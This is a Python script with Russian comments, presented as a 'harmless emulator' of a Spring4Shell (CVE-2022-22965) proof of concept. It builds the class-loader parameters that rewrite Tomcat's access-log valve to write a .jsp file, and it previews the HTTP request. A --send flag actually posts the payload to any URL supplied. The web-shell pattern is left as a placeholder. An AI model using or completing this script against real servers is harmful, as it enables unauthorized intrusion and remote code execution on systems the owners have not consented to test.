#!/usr/bin/env python3

import argparse
import json
import urllib.parse
import requests  # pip install requests

def build_exploit_payload(target_path="/"):
    """
    Формирует "эмулятивный" payload — набор параметров, который демонстрирует,
    каким образом эксплойт мог бы передавать значения для data-binding.
    Здесь мы *не* пытаемся выполнить реальную запись/выполнение.
    """
    # Пример структуры параметров.

    payload = {
        # "property" : "value"  -- здесь имитируем вредоносные поля
        "class.module.classLoader.resources.context.parent.pipeline.first.pattern": "%{pattern}",
        "class.module.classLoader.resources.context.parent.pipeline.first.suffix": ".jsp",
        "class.module.classLoader.resources.context.parent.pipeline.first.directory": target_path
    }
    return payload

def format_request(url, payload):
    """
    Показывает как бы выглядел запрос: method, url, headers, body.
    Мы кодируем payload как application/x-www-form-urlencoded.
    """
    headers = {
        "User-Agent": "PoC-emulator/1.0",
        "Content-Type": "application/x-www-form-urlencoded"
    }
    body = urllib.parse.urlencode(payload)
    request_preview = {
        "method": "POST",
        "url": url,
        "headers": headers,
        "body_preview": body[:1000]  # показываем не более 1000 символов
    }
    return request_preview, headers, body

def main():
    parser = argparse.ArgumentParser(description="Эмулятор PoC CVE-2022-22965 (безвредный).")
    parser.add_argument("--url", default="http://example.com/", help="Целевой URL (по умолчанию example.com).")
    parser.add_argument("--send", action="store_true", help="Если указан, скрипт отправит сформированный запрос (ОПАСНО — только для локального теста).")
    parser.add_argument("--local-path", default="/", help="Целевая директория в эмуляции (по умолчанию /).")
    args = parser.parse_args()

    # 1) Формируем payload (эмуляция)
    payload = build_exploit_payload(target_path=args.local_path)
    print("[*] Сформирован эмулятивный payload (параметры):")
    print(json.dumps(payload, indent=2, ensure_ascii=False))

    # 2) Формируем "представление" HTTP-запроса
    request_preview, headers, body = format_request(args.url, payload)
    print("\n[*] Предпросмотр HTTP-запроса (по умолчанию НЕ отправляется):")
    print(json.dumps(request_preview, indent=2, ensure_ascii=False))

    # 3) По умолчанию — не отправляем
    if args.send:
        try:
            print("\n[!] Флаг --send указан. Отправляем запрос...")
            resp = requests.post(args.url, headers=headers, data=body, timeout=10)
            print("[+] Код ответа:", resp.status_code)
            print("[+] Начало ответа сервера (2000 символов):")
            print(resp.text[:2000])
        except Exception as e:
            print("[-] Ошибка при отправке запроса:", e)
    else:
        print("\n[!] Запрос НЕ отправлен.")

if __name__ == "__main__":
    main()
